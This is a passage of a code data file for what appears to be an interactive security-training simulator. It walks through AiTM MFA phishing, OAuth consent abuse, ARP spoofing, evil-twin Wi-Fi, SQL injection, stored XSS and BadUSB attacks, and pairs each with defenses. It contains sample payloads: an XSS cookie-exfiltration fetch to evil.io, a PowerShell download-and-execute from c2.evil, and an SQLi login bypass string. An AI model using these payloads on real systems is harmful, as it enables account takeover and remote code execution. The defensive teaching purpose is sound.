      insecureHeadline: "Replayable TOTP/SMS MFA + unbound session cookies",
      secureHeadline: "Origin-bound FIDO2 Passkeys + device Token Protection",
      insecureFactors: [
        "TOTP/SMS codes work identically on attacker reverse-proxy domains.",
        "Valid TLS certificates on lookalike domains trick human reviewers.",
        "Stolen session cookies can be replayed from unmanaged devices.",
      ],
      secureFactors: [
        "WebAuthn/FIDO2 signs a challenge bound to the exact origin domain.",
        "Token Protection binds refresh tokens to compliant TPM hardware.",
        "Conditional Access blocks impossible travel & unmanaged browsers.",
      ],
      diffTitle: "Conditional Access & Auth Strength Diff",
      insecureConfig: "- auth_strength: password_plus_totp_or_sms\n- token_protection: disabled\n- require_compliant_device: false",
      secureConfig: "+ auth_strength: phishing_resistant_fido2_passkey\n+ token_protection: hardware_bound\n+ require_compliant_device: true",
    },
    guide: {
      howItWorks:
        "An Adversary-in-the-Middle (AiTM) reverse proxy (e.g., Evilginx) sits between the victim and the real SSO provider. It relays both the password and MFA code live, then steals the resulting authenticated session cookie.",
      types: ["Evilginx / Modlishka Reverse Proxy", "Session Cookie Hijacking", "IDN Homoglyph Lookalikes", "MFA Bypass Phishlets"],
      attackerSteps: [
        "Stand up a reverse proxy on a lookalike domain with a valid TLS certificate.",
        "Send a lure link redirecting the victim through the proxy.",
        "Forward credentials + real TOTP/push MFA to the legitimate IdP.",
        "Capture the Set-Cookie session token and replay it with zero MFA prompt.",
      ],
      staySafe: [
        "Deploy origin-bound FIDO2 / WebAuthn Passkeys—they cannot be relayed.",
        "Inspect the rightmost registrable domain, not the HTTPS padlock.",
        "Enable hardware-bound Token Protection and compliant-device Conditional Access.",
      ],
    },
  },
  {
    id: "kc-oauth-consent",
    title: "Illicit OAuth Consent Grant (No Password!)",
    shortTitle: "OAuth Consent",
    category: "identity",
    subcategory: "Cloud / OAuth",
    tier: "insane",
    gradeLabel: "Master's Level",
    mitreSummary: "T1528 • Steal Application Token",
    summary:
      "Attack happens entirely on the legitimate Microsoft/Google domain—stopped by Admin Consent Policy & Least-Privilege Scope Audits.",
    nodes: [
      { id: "att", label: "Rogue App", sublabel: "TenantGuard", kind: "attacker", x: 95, y: 170 },
      { id: "idp", label: "Real OAuth", sublabel: "microsoftonline", kind: "idp", x: 300, y: 170 },
      { id: "pol", label: "Admin Policy", sublabel: "Consent Gate", kind: "defense", x: 520, y: 170, defenseId: "def-oauth" },
      { id: "cloud", label: "Graph API", sublabel: "Mail & OneDrive", kind: "cloud", x: 730, y: 170 },
      { id: "c2", label: "Token Exfil", sublabel: "offline_access", kind: "c2", x: 910, y: 170 },
    ],
    defenses: [
      {
        id: "def-oauth",
        name: "Admin Consent Workflow & Scope Block",
        shortName: "Admin Consent",
        description: "Blocks users from approving high-risk scopes like Mail.ReadWrite without SecOps review.",
        blocksStepIndex: 2,
        blockedReason:
          "Blocked! Admin Consent Policy denied unverified app TenantGuard from receiving Mail.ReadWrite + offline_access.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "att",
        to: "idp",
        packetLabel: "OAUTH AUTH URL",
        protocol: "OAUTH",
        color: "amber",
        title: "1. Real Microsoft/Google OAuth Link Sent",
        narration:
          "The URL is 100% genuine login dot microsoftonline dot com—so standard phishing URL filters mark it completely safe!",
        artifactTitle: "Genuine OAuth Request",
        artifactBody:
          "https://login.microsoftonline.com/common/oauth2/v2.0/authorize\n?client_id=9f81c2b0-fake\n&scope=Mail.ReadWrite+Files.ReadWrite.All+offline_access",
        mitreId: "T1528",
        howToPrevent: "Audit OAuth scope requests, not just the login domain.",
      },
      {
        id: "s2",
        from: "idp",
        to: "pol",
        packetLabel: "SCOPE CONSENT",
        protocol: "OAUTH",
        color: "violet",
        title: "2. User Sees 'Approve Permissions' Prompt",
        narration:
          "No password is ever asked! Clicking Accept grants the rogue app permanent read/write access to mail and cloud files.",
        artifactTitle: "Requested Delegated Scopes",
        artifactBody:
          "• Mail.ReadWrite (read, delete & send emails)\n• Files.ReadWrite.All (OneDrive & SharePoint)\n• offline_access (persistent refresh token)",
        mitreId: "T1528",
        howToPrevent: "Disable user self-consent for unverified third-party apps.",
      },
      {
        id: "s3",
        from: "pol",
        to: "cloud",
        packetLabel: "REFRESH TOKEN",
        protocol: "OAUTH",
        color: "red",
        title: "3. Persistent Token Issued to Rogue App",
        narration:
          "Without Admin Consent Policy, Microsoft issues a refresh token straight to the attacker's callback URI.",
        artifactTitle: "Token Grant Response",
        artifactBody:
          "redirect_uri: https://collector.sec-tenant-verify.io/cb\nrefresh_token: [PERSISTENT_GRANT_ISSUED]",
        mitreId: "T1528",
        howToPrevent: "Toggle Admin Consent ON to stop the grant!",
        blockedByDefenseId: "def-oauth",
      },
      {
        id: "s4",
        from: "cloud",
        to: "c2",
        packetLabel: "GRAPH EXFIL",
        protocol: "C2",
        color: "red",
        title: "4. Silent API Data Exfiltration",
        narration:
          "Even after password resets, the rogue app keeps downloading emails and files via Graph API until the token is revoked.",
        artifactTitle: "Microsoft Graph API Dump",
        artifactBody:
          "GET /v1.0/me/messages -> 200 OK (exporting mailbox)\nGET /v1.0/me/drive/root -> 200 OK (syncing files)",
        mitreId: "T1114.002",
        howToPrevent: "Revoke suspicious enterprise apps and monitor consent audit logs.",
      },
    ],
    secureComparison: {
      insecureHeadline: "Users can self-approve high-privilege OAuth apps",
      secureHeadline: "Admin Consent Workflow + Least-Privilege Scope Gate",
      insecureFactors: [
        "Unverified third-party apps can request Mail.ReadWrite from end users.",
        "offline_access issues persistent refresh tokens bypassing password resets.",
        "Zero automated alert on newly consented high-risk enterprise apps.",
      ],
      secureFactors: [
        "User consent disabled for high-impact delegated Graph API scopes.",
        "Admin Consent Workflow routes app reviews to SecOps with publisher checks.",
        "Continuous audit alerts auto-revoke anomalous mailbox export grants.",
      ],
      diffTitle: "Entra ID / Workspace OAuth Consent Diff",
      insecureConfig: "- allow_user_consent_for_apps: all_apps\n- high_risk_scopes: Mail.ReadWrite (user_allowed)\n- publisher_verification: optional",
      secureConfig: "+ allow_user_consent_for_apps: verified_low_risk_only\n+ admin_consent_workflow: required_for_mail_files\n+ alert_on_offline_access_grants: enabled",
    },
    guide: {
      howItWorks:
        "Attackers register a rogue OAuth app and lure users onto the REAL Microsoft or Google consent screen. Approving scopes like Mail.ReadWrite and offline_access grants persistent API access with zero password theft.",
      types: ["Illicit Consent Grant", "Device Code OAuth Phishing", "Cross-Tenant App Abuse", "Scope Escalation"],
      attackerSteps: [
        "Register an OAuth app disguised as a compliance or PDF viewer tool.",
        "Send a genuine login.microsoftonline.com / accounts.google.com authorize link.",
        "Request dangerous scopes (Mail.ReadWrite, Files.ReadWrite.All, offline_access).",
        "Use the issued refresh token to silently exfiltrate emails even after password resets.",
      ],
      staySafe: [
        "Disable user self-consent for high-risk third-party app scopes.",
        "Require Admin Consent Workflow with publisher verification.",
        "Audit and revoke unfamiliar enterprise app grants regularly.",
      ],
    },
  },
  {
    id: "kc-arp-mitm",
    title: "ARP Spoofing & MITM Packet Interception",
    shortTitle: "ARP / MITM Sniff",
    category: "networking",
    subcategory: "Packet Interception",
    tier: "advanced",
    gradeLabel: "Bachelor's Level",
    mitreSummary: "T1557.002 • ARP Cache Poisoning",
    summary:
      "Attacker poisons LAN ARP tables to silently intercept, inspect, and modify unencrypted traffic between victim and router.",
    nodes: [
      { id: "vic", label: "Victim PC", sublabel: "192.168.1.42", kind: "victim", x: 100, y: 102 },
      { id: "dai", label: "DAI / VPN", sublabel: "L2 + TLS Guard", kind: "defense", x: 325, y: 102, defenseId: "def-dai" },
      { id: "att", label: "MITM Sniffer", sublabel: "Forged ARP MAC", kind: "attacker", x: 560, y: 102 },
      { id: "gw", label: "LAN Router", sublabel: "192.168.1.1", kind: "relay", x: 820, y: 102 },
    ],
    defenses: [
      {
        id: "def-dai",
        name: "DAI + TLS 1.3 / WireGuard VPN",
        shortName: "DAI + VPN",
        description: "Blocks forged ARP frames at the switch and encrypts all payloads end-to-end.",
        blocksStepIndex: 1,
        blockedReason:
          "Blocked! Dynamic ARP Inspection dropped the spoofed ARP reply, and end-to-end TLS 1.3 / VPN prevented packet inspection.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "vic",
        to: "dai",
        packetLabel: "ARP POISON",
        protocol: "DNS",
        color: "amber",
        title: "1. Attacker Broadcasts Forged ARP Replies",
        narration:
          "On a shared LAN or Wi-Fi, the attacker tells the victim 'I am the router' and tells the router 'I am the victim'.",
        artifactTitle: "Spoofed ARP Frame",
        artifactBody:
          "ARP Reply: 192.168.1.1 is at aa:bb:cc:11:22:33 (ATTACKER_NIC)\nARP Reply: 192.168.1.42 is at aa:bb:cc:11:22:33",
        mitreId: "T1557.002",
        howToPrevent: "Enable Dynamic ARP Inspection (DAI) + DHCP Snooping on managed switches.",
      },
      {
        id: "s2",
        from: "dai",
        to: "att",
        packetLabel: "REROUTE TRAFFIC",
        protocol: "HTTPS",
        color: "red",
        title: "2. Victim Traffic Flows Through Attacker NIC",
        narration:
          "All outbound traffic silently detours through the attacker's laptop before reaching the real gateway.",
        artifactTitle: "MITM Capture Stream",
        artifactBody:
          "ip_forward=1 | tcpdump -i eth0 port 80 or port 443\nCaptured 142 packets from 192.168.1.42",
        mitreId: "T1557.002",
        howToPrevent: "Toggle DAI + VPN ON above to block ARP spoofing & encrypt traffic!",
        blockedByDefenseId: "def-dai",
      },
      {
        id: "s3",
        from: "att",
        to: "gw",
        packetLabel: "SNIFF CLEARTEXT",
        protocol: "SMTP",
        color: "red",
        title: "3. Cleartext Credentials & Tokens Extracted",
        narration:
          "Any HTTP, Telnet, FTP, or downgraded connection exposes passwords and session tokens straight to the sniffer.",
        artifactTitle: "Wireshark HTTP Stream",
        artifactBody:
          "POST /login HTTP/1.1\nHost: legacy-intranet.local\nuser=finance_lead&pass=[INTERCEPTED]",
        mitreId: "T1040",
        howToPrevent: "Enforce HTTPS-Only (HSTS) + TLS 1.3 + always-on WireGuard VPN.",
      },
    ],
    secureComparison: {
      insecureHeadline: "Open LAN switch + cleartext HTTP internal apps",
      secureHeadline: "Dynamic ARP Inspection + TLS 1.3 + WireGuard VPN",
      insecureFactors: [
        "Switch accepts forged gratuitous ARP replies from any device.",
        "Legacy HTTP / unencrypted internal tools send passwords in plaintext.",
        "No VPN encryption when connecting to shared Wi-Fi networks.",
      ],
      secureFactors: [
        "DAI validates ARP packets against trusted DHCP snooping bindings.",
        "HSTS + TLS 1.3 prevent plaintext sniffing and SSL stripping.",
        "Always-on WireGuard VPN encapsulates all traffic in encrypted tunnels.",
      ],
      diffTitle: "Switch & Transport Hardening Diff",
      insecureConfig: "- switchport arp inspection: disabled\n- intranet_url: http:// (cleartext)\n- public_wifi_vpn: optional",
      secureConfig: "+ ip arp inspection vlan 10\n+ strict_transport_security: max-age=31536000; preload\n+ wireguard_always_on_vpn: required",
    },
    guide: {
      howItWorks:
        "ARP has no built-in authentication. An attacker on the same LAN broadcasts fake ARP replies so both the victim and the router send all packets through the attacker's network card first.",
      types: ["ARP Cache Poisoning", "Passive Packet Sniffing", "SSL Stripping / Downgrade", "DNS Spoofing on LAN"],
      attackerSteps: [
        "Join the same local Ethernet or Wi-Fi subnet as the victim.",
        "Send forged ARP replies associating the router IP with the attacker's MAC.",
        "Enable IP forwarding so traffic keeps flowing silently without disconnecting.",
        "Capture cleartext credentials, cookies, or DNS metadata via Wireshark/tcpdump.",
      ],
      staySafe: [
        "Enable Dynamic ARP Inspection (DAI) + DHCP Snooping on managed switches.",
        "Enforce HTTPS-Only (HSTS) and TLS 1.3 everywhere—never use cleartext HTTP.",
        "Use an always-on WireGuard/IPsec VPN on shared or untrusted networks.",
      ],
    },
  },
  {
    id: "kc-evil-twin",
    title: "Evil-Twin Public Wi-Fi Captive Portal",
    shortTitle: "Evil-Twin Wi-Fi",
    category: "networking",
    subcategory: "Wireless / Rogue AP",
    tier: "intermediate",
    gradeLabel: "Class 11–12",
    mitreSummary: "T1557 • Rogue Access Point",
    summary:
      "Fake café/airport Wi-Fi clones the real SSID name, traps devices with a stronger signal, and harvests logins via a captive portal.",
    nodes: [
      { id: "dev", label: "Phone / Laptop", sublabel: "Auto-Join ON", kind: "victim", x: 100, y: 102 },
      { id: "vpn", label: "VPN + Cert", sublabel: "No Auto-Join", kind: "defense", x: 335, y: 102, defenseId: "def-eviltwin" },
      { id: "ap", label: "Rogue AP", sublabel: "Cafe_Free_WiFi", kind: "attacker", x: 585, y: 102 },
      { id: "cap", label: "Fake Portal", sublabel: "DNS Hijack", kind: "c2", x: 840, y: 102 },
    ],
    defenses: [
      {
        id: "def-eviltwin",
        name: "Disable Auto-Join + Always-On VPN",
        shortName: "VPN + No Auto-Join",
        description: "Prevents silent roaming to rogue APs and detects fake captive portals.",
        blocksStepIndex: 1,
        blockedReason:
          "Blocked! Device refused to auto-connect to the unencrypted rogue SSID and required VPN/WPA3 certificate auth.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "dev",
        to: "vpn",
        packetLabel: "PROBE REQUEST",
        protocol: "DNS",
        color: "amber",
        title: "1. Rogue AP Clones Trusted Café SSID",
        narration:
          "Attacker broadcasts 'Cafe_Free_WiFi' at higher signal power to trick nearby laptops and phones into switching.",
        artifactTitle: "802.11 Beacon Frame",
        artifactBody:
          "SSID: Cafe_Free_WiFi | Security: OPEN\nBSSID: de:ad:be:ef:00:01 | Signal: -32 dBm (stronger than real AP)",
        mitreId: "T1557",
        howToPrevent: "Turn off Wi-Fi auto-join and prefer personal hotspot on untrusted networks.",
      },
      {
        id: "s2",
        from: "vpn",
        to: "ap",
        packetLabel: "AUTO-CONNECT",
        protocol: "HTTPS",
        color: "red",
        title: "2. Victim Associates & Hits Attacker DNS",
        narration:
          "Every DNS lookup is hijacked to return the attacker's local IP address (10.0.0.1).",
        artifactTitle: "Rogue DNS Reply",
        artifactBody:
          "QUERY: *.google.com -> ANSWER: 10.0.0.1 (Captive Portal)",
        mitreId: "T1557",
        howToPrevent: "Enable Disable Auto-Join + Always-On VPN above!",
        blockedByDefenseId: "def-eviltwin",
      },
      {
        id: "s3",
        from: "ap",
        to: "cap",
        packetLabel: "PORTAL LOGIN",
        protocol: "HTTPS",
        color: "red",
        title: "3. Fake Captive Portal Steals Credentials",
        narration:
          "A popup asks the user to 'Sign in with Google or Microsoft to unlock Free Wi-Fi' and stores the password.",
        artifactTitle: "Captive Portal Capture",
        artifactBody:
          "POST http://10.0.0.1/wifi-auth\nprovider=microsoft&email=victim@corp.com&status=captured",
        mitreId: "T1556",
        howToPrevent: "Never enter corporate/email passwords into a public Wi-Fi login popup.",
      },
    ],
    secureComparison: {
      insecureHeadline: "Open Wi-Fi auto-join + captive portal credential entry",
      secureHeadline: "WPA3-Enterprise / Hotspot + Always-On VPN",
      insecureFactors: [
        "Open networks broadcast zero identity proof (any AP can clone the name).",
        "Auto-join silently reconnects devices to evil-twin beacons.",
        "Users trust browser popups demanding email/SSO logins for Wi-Fi.",
      ],
      secureFactors: [
        "Disable auto-join and forget untrusted public Wi-Fi SSIDs.",
        "Use cellular hotspot or WPA3-Enterprise with server cert validation.",
        "Always-on VPN encrypts DNS and HTTP even on compromised hotspots.",
      ],
      diffTitle: "Wireless Security Profile Diff",
      insecureConfig: "- wifi_auto_join_open_networks: true\n- dns_encryption: off\n- corporate_vpn: manual",
      secureConfig: "+ wifi_auto_join_open_networks: false\n+ dns_over_https: enforced\n+ always_on_vpn: enabled",
    },
    guide: {
      howItWorks:
        "Open Wi-Fi names (SSIDs) are unauthenticated. An attacker broadcasts a stronger fake hotspot with the exact same name as a café or airport network, hijacks DNS, and displays a fake login portal.",
      types: ["Evil-Twin Open AP", "Captive Portal Credential Clone", "Deauthentication Force-Reconnect", "Rogue Wi-Fi Pineapple"],
      attackerSteps: [
        "Scan nearby popular SSIDs (e.g., Cafe_Free_WiFi).",
        "Broadcast a clone AP at higher signal power and run a rogue DNS/DHCP server.",
        "Serve a convincing 'Sign in with Microsoft/Google for Wi-Fi' captive portal.",
        "Capture submitted passwords and monitor subsequent traffic.",
      ],
      staySafe: [
        "Disable auto-join for open Wi-Fi networks on phones and laptops.",
        "Prefer cellular hotspot or WPA3-Enterprise with cert validation.",
        "Never type email or corporate credentials into a public Wi-Fi popup.",
      ],
    },
  },
  {
    id: "kc-sqli",
    title: "SQL Injection Authentication Bypass",
    shortTitle: "SQL Injection",
    category: "webapp",
    subcategory: "Injection",
    tier: "advanced",
    gradeLabel: "Bachelor's Level",
    mitreSummary: "T1190 • Exploit Public-Facing App",
    summary:
      "Unsanitized login input breaks out of SQL quotes to bypass password checks and gain instant admin access.",
    nodes: [
      { id: "att", label: "Attacker", sublabel: "Browser / curl", kind: "attacker", x: 95, y: 102 },
      { id: "waf", label: "Param Query", sublabel: "Prepared SQL", kind: "defense", x: 325, y: 102, defenseId: "def-sqli" },
      { id: "api", label: "Web API", sublabel: "POST /login", kind: "relay", x: 565, y: 102 },
      { id: "db", label: "SQL Database", sublabel: "users Table", kind: "c2", x: 830, y: 102 },
    ],
    defenses: [
      {
        id: "def-sqli",
        name: "Parameterized Queries (Prepared Statements)",
        shortName: "Prepared SQL",
        description: "Binds user input strictly as data—never executable SQL syntax.",
        blocksStepIndex: 1,
        blockedReason:
          "Blocked! Prepared statement treated `' OR '1'='1' --` as a literal username string; 0 rows returned.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "att",
        to: "waf",
        packetLabel: "SQL PAYLOAD",
        protocol: "HTTPS",
        color: "amber",
        title: "1. Attacker Submits Quote-Breaking Payload",
        narration:
          "Instead of a normal username, the attacker enters admin quote OR one equals one comment.",
        artifactTitle: "Malicious HTTP POST Body",
        artifactBody:
          "POST /api/login HTTP/1.1\n{ \"username\": \"admin' OR '1'='1' --\", \"password\": \"x\" }",
        mitreId: "T1190",
        howToPrevent: "Never trust raw user input inside backend database queries.",
      },
      {
        id: "s2",
        from: "waf",
        to: "api",
        packetLabel: "STRING CONCAT",
        protocol: "HTTPS",
        color: "red",
        title: "2. Vulnerable App Concatenates Raw SQL",
        narration:
          "Because the backend glued strings together, the attacker's payload rewrites the SQL logic to always evaluate TRUE.",
        artifactTitle: "Resulting Backend SQL Query",
        artifactBody:
          "SELECT * FROM users WHERE user = 'admin' OR '1'='1' --' AND pass = 'x';\n-- password check completely commented out!",
        mitreId: "T1190",
        howToPrevent: "Toggle Prepared SQL ON above to neutralize injection!",
        blockedByDefenseId: "def-sqli",
      },
      {
        id: "s3",
        from: "api",
        to: "db",
        packetLabel: "ADMIN SESSION",
        protocol: "C2",
        color: "red",
        title: "3. Database Returns Admin Row → Full Compromise",
        narration:
          "The database returns the very first admin account and issues a valid session cookie with zero password needed.",
        artifactTitle: "HTTP 200 Login Bypass",
        artifactBody:
          "Set-Cookie: session=admin_jwt_valid\nACCESS: Full admin dashboard & customer table dump.",
        mitreId: "T1190",
        howToPrevent: "Use ORM/parameterized queries, least-privilege DB roles, and WAF alerts.",
      },
    ],
    secureComparison: {
      insecureHeadline: "String-concatenated SQL queries with raw input",
      secureHeadline: "Parameterized prepared statements + least-privilege DB",
      insecureFactors: [
        "User input is interpolated directly into SQL command text.",
        "Database account has full DROP/SELECT * admin permissions.",
        "Verbose SQL error messages leak table & column names.",
      ],
      secureFactors: [
        "Prepared statements / ORMs strictly separate code from data.",
        "App DB user has minimal scoped CRUD privileges.",
        "Input validation + WAF rules monitor anomalous SQL patterns.",
      ],
      diffTitle: "Backend SQL Query Diff",
      insecureConfig: "- const q = `SELECT * FROM users WHERE user='${u}' AND pass='${p}'`;",
      secureConfig: "+ const q = db.select().from(users).where(eq(users.username, u));\n+ // password verified separately via bcrypt/scrypt",
    },
    guide: {
      howItWorks:
        "When a web app pastes raw user input directly into a SQL query string, attackers inject quotes and SQL keywords (' OR '1'='1' --) to change the query's logic and bypass authentication or dump tables.",
      types: ["In-Band / Error-Based SQLi", "UNION-Based Extraction", "Blind Boolean SQLi", "Time-Based Blind SQLi"],
      attackerSteps: [
        "Probe login forms, search bars, or URL parameters with single quotes.",
        "Detect SQL syntax changes or verbose database error leaks.",
        "Craft a tautology or UNION payload to bypass password checks or read tables.",
        "Exfiltrate user data or escalate to admin session.",
      ],
      staySafe: [
        "Always use parameterized queries (prepared statements) or safe ORMs.",
        "Run app DB connections with least-privilege scoped accounts.",
        "Hide raw SQL error messages in production and add WAF monitoring.",
      ],
    },
  },
  {
    id: "kc-stored-xss",
    title: "Stored XSS Session Cookie Theft",
    shortTitle: "Stored XSS",
    category: "webapp",
    subcategory: "Client-Side / XSS",
    tier: "advanced",
    gradeLabel: "Bachelor's Level",
    mitreSummary: "T1189 • Drive-By Compromise",
    summary:
      "Malicious script saved in a comment or profile executes inside every victim's browser to exfiltrate session cookies.",
    nodes: [
      { id: "att", label: "Attacker", sublabel: "Injects <script>", kind: "attacker", x: 95, y: 102 },
      { id: "db", label: "App Server", sublabel: "Saves Raw HTML", kind: "relay", x: 300, y: 102 },
      { id: "csp", label: "CSP + HttpOnly", sublabel: "Output Escape", kind: "defense", x: 525, y: 102, defenseId: "def-xss" },
      { id: "vic", label: "Victim Browser", sublabel: "Executes JS", kind: "victim", x: 740, y: 102 },
      { id: "c2", label: "Cookie Drop", sublabel: "Session Hijack", kind: "c2", x: 915, y: 102 },
    ],
    defenses: [
      {
        id: "def-xss",
        name: "CSP + Output Escaping + HttpOnly",
        shortName: "CSP + HttpOnly",
        description: "Escapes HTML, blocks inline scripts, and hides session cookies from JavaScript.",
        blocksStepIndex: 2,
        blockedReason:
          "Blocked! Output escaping rendered text safely, CSP blocked inline script execution, and HttpOnly hid document.cookie.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "att",
        to: "db",
        packetLabel: "POST SCRIPT",
        protocol: "HTTPS",
        color: "amber",
        title: "1. Attacker Posts Script Inside Comment Field",
        narration:
          "The attacker submits a harmless-looking support ticket containing a hidden JavaScript tag.",
        artifactTitle: "Stored Payload",
        artifactBody:
          "<img src=x onerror=\"fetch('https://evil.io/?c='+document.cookie)\">",
        mitreId: "T1189",
        howToPrevent: "Always escape/encode untrusted output before rendering in HTML.",
      },
      {
        id: "s2",
        from: "db",
        to: "csp",
        packetLabel: "SERVE RAW DOM",
        protocol: "HTTPS",
        color: "red",
        title: "2. Victim Loads Page With Unescaped HTML",
        narration:
          "An admin opens the ticket page and the vulnerable app injects the raw script directly into the browser DOM.",
        artifactTitle: "Vulnerable Render",
        artifactBody:
          "dangerouslySetInnerHTML={{ __html: comment.body }}\n// No Content-Security-Policy header set!",
        mitreId: "T1189",
        howToPrevent: "Toggle CSP + HttpOnly ON above to neutralize script execution!",
        blockedByDefenseId: "def-xss",
      },
      {
        id: "s3",
        from: "csp",
        to: "vic",
        packetLabel: "READ COOKIE",
        protocol: "HTTPS",
        color: "red",
        title: "3. Script Reads document.cookie Silently",
        narration:
          "Because HttpOnly wasn't set on the session cookie, attacker JavaScript reads it instantly.",
        artifactTitle: "DOM Execution",
        artifactBody:
          "document.cookie -> \"session_id=adm_88291ab...; role=admin\"",
        mitreId: "T1539",
        howToPrevent: "Mark all auth cookies HttpOnly; Secure; SameSite=Lax.",
      },
      {
        id: "s4",
        from: "vic",
        to: "c2",
        packetLabel: "EXFIL COOKIE",
        protocol: "C2",
        color: "red",
        title: "4. Admin Session Stolen by Attacker",
        narration:
          "The cookie beacons to evil.io and the attacker hijacks the admin session immediately.",
        artifactTitle: "C2 Cookie Collector",
        artifactBody:
          "GET https://evil.io/?c=session_id=adm_88291ab...\nRESULT: Admin account hijacked!",
        mitreId: "T1539",
        howToPrevent: "Combine React auto-escaping + strict CSP + HttpOnly cookies.",
      },
    ],
    secureComparison: {
      insecureHeadline: "Raw HTML rendering + JS-readable session cookies",
      secureHeadline: "Output escaping + strict CSP + HttpOnly; Secure cookies",
      insecureFactors: [
        "App renders user content as raw HTML (dangerouslySetInnerHTML).",
        "Session cookie missing HttpOnly flag, readable via document.cookie.",
        "No Content-Security-Policy (CSP) blocking inline scripts or external fetch.",
      ],
      secureFactors: [
        "Framework auto-escapes all untrusted text by default.",
        "HttpOnly; Secure; SameSite=Lax protects auth tokens from JS.",
        "Strict Content-Security-Policy blocks unauthorized scripts and beacons.",
      ],
      diffTitle: "Security Header & Cookie Diff",
      insecureConfig: "- Set-Cookie: session=abc; Path=/\n- Content-Security-Policy: (missing)",
      secureConfig: "+ Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Lax\n+ Content-Security-Policy: default-src 'self'; script-src 'self';",
    },
    guide: {
      howItWorks:
        "Cross-Site Scripting occurs when an app renders untrusted user input as raw HTML. Attackers store malicious JavaScript inside comments or tickets that executes automatically inside every visitor's browser.",
      types: ["Stored (Persistent) XSS", "Reflected XSS (via URL)", "DOM-Based XSS", "Blind XSS (admin panels)"],
      attackerSteps: [
        "Find an input field rendered without HTML escaping (comment, bio, ticket).",
        "Submit a script or event-handler payload (<img onerror=...>).",
        "Wait for a victim or admin to view the page in their browser.",
        "Silently read document.cookie or perform actions as the victim.",
      ],
      staySafe: [
        "Use framework auto-escaping and avoid raw HTML injection.",
        "Set HttpOnly; Secure; SameSite=Lax on all session cookies.",
        "Deploy a strict Content-Security-Policy (CSP) blocking inline scripts.",
      ],
    },
  },
  {
    id: "kc-usb-drop",
    title: "USB Drop / BadUSB HID Baiting",
    shortTitle: "USB Drop / Bait",
    category: "social",
    subcategory: "Physical Baiting",
    tier: "intermediate",
    gradeLabel: "Class 11–12",
    mitreSummary: "T1091 • Removable Media / HID",
    summary:
      "A '2026 Salaries' USB left in the parking lot impersonates a keyboard (BadUSB) and types a reverse-shell command in 2 seconds.",
    nodes: [
      { id: "usb", label: "Dropped USB", sublabel: "Salaries_2026", kind: "attacker", x: 95, y: 102 },
      { id: "pol", label: "USB Control", sublabel: "Port Allowlist", kind: "defense", x: 330, y: 102, defenseId: "def-usb" },
      { id: "pc", label: "Workstation", sublabel: "HID Keystrokes", kind: "victim", x: 585, y: 102 },
      { id: "c2", label: "Reverse Shell", sublabel: "Attacker C2", kind: "c2", x: 840, y: 102 },
    ],
    defenses: [
      {
        id: "def-usb",
        name: "USB Port Control + Never Plug Found Drives",
        shortName: "USB Port Lock",
        description: "Blocks unauthorized removable storage & unknown HID devices at the OS policy layer.",
        blocksStepIndex: 1,
        blockedReason:
          "Blocked! Endpoint device control rejected the unauthorized USB vendor ID and employee turned the drive in to Security.",
      },
    ],
    steps: [
      {
        id: "s1",
        from: "usb",
        to: "pol",
        packetLabel: "BAIT PLUG-IN",
        protocol: "SMB/DOC",
        color: "amber",
        title: "1. Curiosity Triggers Plug-In",
        narration:
          "An employee finds a labeled USB stick ('Executive Bonus List') in the lobby and plugs it in to return it.",
        artifactTitle: "Physical Baiting Vector",
        artifactBody:
          "DEVICE: RubberDucky / BadUSB (spoofs HID Keyboard)\nLABEL: 'Q4_Confidential_Salaries.xlsx'",
        mitreId: "T1091",
        howToPrevent: "Never plug an unknown USB stick into a work or personal computer—turn it in to Security.",
      },
      {
        id: "s2",
        from: "pol",
        to: "pc",
        packetLabel: "HID INJECT",
        protocol: "SMB/DOC",
        color: "red",
        title: "2. Fake Keyboard Injects Shell Command",
        narration:
          "Within 2 seconds, the USB poses as a keyboard, opens a terminal, and types a hidden download command.",
        artifactTitle: "Injected Keystroke Payload",
        artifactBody:
          "WIN+R -> powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('https://c2.evil/p.ps1')",
        mitreId: "T1059.001",
        howToPrevent: "Toggle USB Port Lock ON above to block unauthorized devices!",
        blockedByDefenseId: "def-usb",
      },
      {
        id: "s3",
        from: "pc",
        to: "c2",
        packetLabel: "SHELL BEACON",
        protocol: "C2",
        color: "red",
        title: "3. Endpoint Connects Back to Attacker C2",
        narration:
          "The attacker gains remote command execution inside the corporate LAN bypassing perimeter firewalls.",
        artifactTitle: "C2 Reverse Shell Active",
        artifactBody:
          "CONNECTED: corp-laptop-04 -> 91.214.124.19:443\nPRIVILEGE: user (lateral movement started)",
        mitreId: "T1071",
        howToPrevent: "Enforce USB device allowlisting + restrict PowerShell + security awareness drills.",
      },
    ],
    secureComparison: {
      insecureHeadline: "Unrestricted USB ports + no unknown-device awareness",
      secureHeadline: "OS USB Device Control + Zero-Trust physical reporting",
      insecureFactors: [
        "Workstations trust any newly plugged HID keyboard or flash drive.",
        "Employees plug found drives in to 'check who owns it'.",
        "Unrestricted PowerShell lets injected scripts download C2 stages.",
      ],
      secureFactors: [
        "MDM/EDR blocks unauthorized removable storage & unknown HID IDs.",
        "Constrained Language Mode hardens PowerShell against drop-ins.",
        "Clear policy: turn found USB drives directly into Security / IT.",
      ],
      diffTitle: "Endpoint Device Policy Diff",
      insecureConfig: "- removable_storage_policy: allow_all\n- unknown_hid_devices: auto_trust",
      secureConfig: "+ removable_storage_policy: allowlist_encrypted_only\n+ unknown_hid_devices: block_and_alert_soc",
    },
    guide: {
      howItWorks:
        "Physical baiting exploits human curiosity. A dropped USB labeled '2026 Salaries' may contain malware—or act as a BadUSB keyboard that rapidly types hidden terminal commands the instant it's plugged in.",
      types: ["BadUSB / RubberDucky HID", "Malicious Macro Files on Drive", "Juice-Jacking Charge Cables", "Social Baiting Labels"],
      attackerSteps: [
        "Label USB drives with enticing titles ('Bonus List', 'HR Layoffs').",
        "Drop them in parking lots, lobbies, or conference rooms.",
        "When plugged in, the USB poses as a keyboard and opens a hidden shell.",
        "Download a reverse-shell beacon connecting straight out to C2.",
      ],
      staySafe: [
        "Never plug unknown or found USB drives into any computer.",
        "Hand found drives directly to Security / IT for safe inspection.",
        "Enforce MDM/EDR USB device allowlisting and PowerShell restrictions.",
      ],
    },
  },
];
